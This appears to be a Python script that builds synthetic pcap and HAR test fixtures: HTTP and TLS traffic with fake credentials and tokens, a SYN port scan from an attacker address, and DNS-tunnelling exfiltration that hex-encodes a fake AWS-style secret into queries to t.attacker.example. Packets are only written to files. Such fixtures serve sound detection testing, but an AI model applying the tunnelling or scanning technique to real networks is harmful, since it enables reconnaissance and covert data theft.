#!/usr/bin/env -S uv run --script
# /// script
# dependencies = ["scapy"]
# ///
# Synthetic captures. The TLS session is a real handshake with crypto/certificate/chain,
# decryptable in Wireshark with tls_keylog.txt (Preferences > Protocols > TLS > (Pre)-Master-Secret log).
import json
import ssl
from pathlib import Path

from scapy.layers.dns import DNS, DNSQR, DNSRR
from scapy.layers.inet import ICMP, IP, TCP, UDP
from scapy.layers.l2 import ARP, Ether
from scapy.utils import PcapNgWriter, wrpcap

root = Path(__file__).resolve().parent.parent
repo = root.parent
chain = repo / 'crypto' / 'certificate' / 'chain'
pcap_dir = root / 'pcap'
har_dir = root / 'har'
pcap_dir.mkdir(exist_ok=True)
har_dir.mkdir(exist_ok=True)

CLIENT, SERVER, RESOLVER, ATTACKER = '192.0.2.10', '198.51.100.20', '192.0.2.53', '203.0.113.66'
CLIENT_MAC, SERVER_MAC = '02:00:00:00:00:10', '02:00:00:00:00:20'
start = 1372075200.0
packets = []


def add(packet, gap=0.001):
    global start
    start += gap
    packet.time = start
    packets.append(packet)


def ether(src=CLIENT, dst=SERVER):
    forward = src == CLIENT
    return Ether(src=CLIENT_MAC if forward else SERVER_MAC, dst=SERVER_MAC if forward else CLIENT_MAC) / IP(src=src, dst=dst)


def tcp_session(sport, dport, exchanges, client=CLIENT, server=SERVER):
    client_seq, server_seq = 1000, 5000
    add(ether(client, server) / TCP(sport=sport, dport=dport, flags='S', seq=client_seq))
    add(ether(server, client) / TCP(sport=dport, dport=sport, flags='SA', seq=server_seq, ack=client_seq + 1))
    client_seq += 1
    server_seq += 1
    add(ether(client, server) / TCP(sport=sport, dport=dport, flags='A', seq=client_seq, ack=server_seq))
    for from_client, data in exchanges:
        for offset in range(0, len(data), 1400):
            segment = data[offset:offset + 1400]
            if from_client:
                add(ether(client, server) / TCP(sport=sport, dport=dport, flags='PA', seq=client_seq, ack=server_seq) / segment)
                client_seq += len(segment)
            else:
                add(ether(server, client) / TCP(sport=dport, dport=sport, flags='PA', seq=server_seq, ack=client_seq) / segment)
                server_seq += len(segment)
    add(ether(client, server) / TCP(sport=sport, dport=dport, flags='FA', seq=client_seq, ack=server_seq))
    add(ether(server, client) / TCP(sport=dport, dport=sport, flags='FA', seq=server_seq, ack=client_seq + 1))
    add(ether(client, server) / TCP(sport=sport, dport=dport, flags='A', seq=client_seq + 1, ack=server_seq + 1))


add(Ether(src=CLIENT_MAC, dst='ff:ff:ff:ff:ff:ff') / ARP(op=1, hwsrc=CLIENT_MAC, psrc=CLIENT, pdst=RESOLVER))
add(Ether(src=SERVER_MAC, dst=CLIENT_MAC) / ARP(op=2, hwsrc=SERVER_MAC, psrc=RESOLVER, hwdst=CLIENT_MAC, pdst=CLIENT))
for qtype, answer in (('A', DNSRR(rrname='test-files.example', type='A', rdata=SERVER, ttl=300)),
                      ('AAAA', DNSRR(rrname='test-files.example', type='AAAA', rdata='2001:db8::20', ttl=300)),
                      ('TXT', DNSRR(rrname='test-files.example', type='TXT', rdata='v=spf1 -all', ttl=300))):
    query = DNS(id=0x1000 + len(packets), rd=1, qd=DNSQR(qname='test-files.example', qtype=qtype))
    add(ether(CLIENT, RESOLVER) / UDP(sport=53000 + len(packets), dport=53) / query)
    add(ether(RESOLVER, CLIENT) / UDP(sport=53, dport=53000 + len(packets) - 1) / DNS(id=query.id, qr=1, aa=1, rd=1, ra=1, qd=query.qd, an=answer))
add(ether(CLIENT, SERVER) / ICMP(type=8, id=1, seq=1) / b'test_files ping')
add(ether(SERVER, CLIENT) / ICMP(type=0, id=1, seq=1) / b'test_files ping')

countryinfo = (repo / 'data' / 'countryinfo.json').read_bytes()
http_request = b'GET /data/countryinfo.json HTTP/1.1\r\nHost: test-files.example\r\nUser-Agent: test_files/1.0\r\nAccept: application/json\r\n\r\n'
http_response = (
    b'HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: ' + str(len(countryinfo)).encode()
    + b'\r\nDate: Mon, 24 Jun 2013 12:00:00 GMT\r\nServer: nginx\r\n\r\n' + countryinfo
)
login = b'POST /login HTTP/1.1\r\nHost: test-files.example\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 31\r\n\r\nusername=jane&password=p4ssw0rd'
tcp_session(49152, 80, [(True, http_request), (False, http_response), (True, login), (False, b'HTTP/1.1 302 Found\r\nLocation: /\r\nSet-Cookie: session=FAKE-SESSION-TOKEN; HttpOnly\r\nContent-Length: 0\r\n\r\n')])

# Real TLS 1.3 handshake in memory, bytes recorded in order
keylog = root / 'pcap' / 'tls_keylog.txt'
keylog.unlink(missing_ok=True)
server_context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
server_context.load_cert_chain(chain / 'fullchain.pem', chain / 'leaf_key.pem')
client_context = ssl.create_default_context(cafile=chain / 'root_ca_cert.pem')
client_context.keylog_filename = str(keylog)
client_context.set_alpn_protocols(['http/1.1'])
server_context.set_alpn_protocols(['http/1.1'])
c_in, c_out, s_in, s_out = ssl.MemoryBIO(), ssl.MemoryBIO(), ssl.MemoryBIO(), ssl.MemoryBIO()
client = client_context.wrap_bio(c_in, c_out, server_hostname='test-files.example')
server = server_context.wrap_bio(s_in, s_out, server_side=True)
flights = []


def pump():
    moved = False
    for source, target, from_client in ((c_out, s_in, True), (s_out, c_in, False)):
        data = source.read()
        if data:
            flights.append((from_client, data))
            target.write(data)
            moved = True
    return moved


done = {'client': False, 'server': False}
while not all(done.values()):
    for name, side in (('client', client), ('server', server)):
        if not done[name]:
            try:
                side.do_handshake()
                done[name] = True
            except ssl.SSLWantReadError:
                pass
    pump()
client.write(http_request)
pump()
assert server.read(4096) == http_request
server.write(http_response)
pump()
received = b''
while len(received) < len(http_response):
    received += client.read(65536)
pump()
tcp_session(49153, 443, flights)

with PcapNgWriter(str(pcap_dir / 'arp_dns_icmp_http_tls.pcapng')) as writer:
    for packet in packets:
        writer.write(packet)

# SYN scan from the attacker in cloud_native/log, classic pcap
packets = []
for port in (21, 22, 23, 25, 80, 110, 143, 443, 445, 3306, 3389, 5432, 6379, 8080, 8443, 9200):
    add(Ether(src='02:00:00:00:00:66', dst=SERVER_MAC) / IP(src=ATTACKER, dst=SERVER) / TCP(sport=40000 + port, dport=port, flags='S', seq=1), 0.0001)
    reply = 'SA' if port in (22, 80, 443) else 'RA'
    add(Ether(src=SERVER_MAC, dst='02:00:00:00:00:66') / IP(src=SERVER, dst=ATTACKER) / TCP(sport=port, dport=40000 + port, flags=reply, seq=7, ack=2), 0.0001)
wrpcap(str(pcap_dir / 'syn_port_scan.pcap'), packets)

# DNS tunnelling: data hex-encoded in long subdomains
packets = []
secret = b'FAKE exfiltrated data: AKIAIOSFODNN7EXAMPLE'
for index in range(0, len(secret), 20):
    label = secret[index:index + 20].hex()
    add(ether(CLIENT, RESOLVER) / UDP(sport=54000 + index, dport=53) / DNS(id=index, rd=1, qd=DNSQR(qname=f'{label}.{index}.t.attacker.example', qtype='TXT')))
wrpcap(str(pcap_dir / 'dns_tunnelling_exfiltration.pcap'), packets)

har = {
    'log': {
        'version': '1.2',
        'creator': {'name': 'test_files', 'version': '1.0'},
        'pages': [{'startedDateTime': '2013-06-24T12:00:00.000Z', 'id': 'page_1', 'title': 'countryinfo', 'pageTimings': {'onContentLoad': 120, 'onLoad': 180}}],
        'entries': [
            {
                'pageref': 'page_1',
                'startedDateTime': '2013-06-24T12:00:00.000Z',
                'time': 42,
                'request': {
                    'method': 'GET', 'url': 'https://test-files.example/data/countryinfo.json', 'httpVersion': 'HTTP/1.1',
                    'cookies': [{'name': 'session', 'value': 'FAKE-SESSION-TOKEN'}],
                    'headers': [{'name': 'Host', 'value': 'test-files.example'}, {'name': 'Authorization', 'value': 'Bearer FAKE.JWT.TOKEN'}],
                    'queryString': [], 'headersSize': -1, 'bodySize': 0,
                },
                'response': {
                    'status': 200, 'statusText': 'OK', 'httpVersion': 'HTTP/1.1', 'cookies': [],
                    'headers': [{'name': 'Content-Type', 'value': 'application/json'}],
                    'content': {'size': len(countryinfo), 'mimeType': 'application/json', 'text': countryinfo.decode()},
                    'redirectURL': '', 'headersSize': -1, 'bodySize': len(countryinfo),
                },
                'cache': {},
                'timings': {'blocked': 1, 'dns': 5, 'connect': 10, 'ssl': 8, 'send': 1, 'wait': 15, 'receive': 2},
                'serverIPAddress': SERVER,
            },
            {
                'pageref': 'page_1',
                'startedDateTime': '2013-06-24T12:00:01.000Z',
                'time': 30,
                'request': {
                    'method': 'POST', 'url': 'https://test-files.example/login', 'httpVersion': 'HTTP/1.1', 'cookies': [],
                    'headers': [{'name': 'Content-Type', 'value': 'application/x-www-form-urlencoded'}],
                    'queryString': [], 'postData': {'mimeType': 'application/x-www-form-urlencoded', 'text': 'username=jane&password=p4ssw0rd'},
                    'headersSize': -1, 'bodySize': 31,
                },
                'response': {
                    'status': 302, 'statusText': 'Found', 'httpVersion': 'HTTP/1.1',
                    'cookies': [{'name': 'session', 'value': 'FAKE-SESSION-TOKEN', 'httpOnly': True}],
                    'headers': [{'name': 'Location', 'value': '/'}],
                    'content': {'size': 0, 'mimeType': 'text/html'}, 'redirectURL': '/', 'headersSize': -1, 'bodySize': 0,
                },
                'cache': {},
                'timings': {'send': 1, 'wait': 25, 'receive': 1},
            },
        ],
    }
}
(har_dir / 'countryinfo_with_credentials.har').write_text(json.dumps(har, indent=2) + '\n')
